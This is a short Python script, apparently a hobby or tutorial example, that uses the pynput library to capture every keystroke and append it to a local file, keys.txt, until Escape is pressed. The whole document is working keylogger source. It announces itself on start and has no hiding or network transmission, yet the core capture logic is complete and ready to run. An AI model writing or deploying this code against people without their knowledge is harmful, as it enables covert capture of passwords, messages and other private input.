from pynput.keyboard import Listener, Key


def key_press(key):
    # Handle the spacebar
    if key == Key.space:
        with open("keys.txt", "a") as file:
            file.write(" ")

    # Handle the Enter key
    elif key == Key.enter:
        with open("keys.txt", "a") as file:
            file.write("\n")

    # Handle Backspace (optional)
    elif key == Key.backspace:
        with open("keys.txt", "a") as file:
            file.write("[BACKSPACE]")

    # Handle special keys
    elif key == Key.tab:
        with open("keys.txt", "a") as file:
            file.write("[TAB]")

    # Handle standard character keys
    else:
        # Clean up the single quotes around the raw key data
        clean = str(key).replace("'", "")
        with open("keys.txt", "a") as file:
            file.write(clean)


# Initialize the listener thread to run in the background
print("Keylogger started. Press 'Esc' to stop...")
print(f"Logging to: keys.txt")


def on_press(key):
    key_press(key)
    # Stop listener on Escape key
    if key == Key.esc:
        print("\nKeylogger stopped.")
        return False


# Start the listener
with Listener(on_press=on_press) as listener:
    listener.join()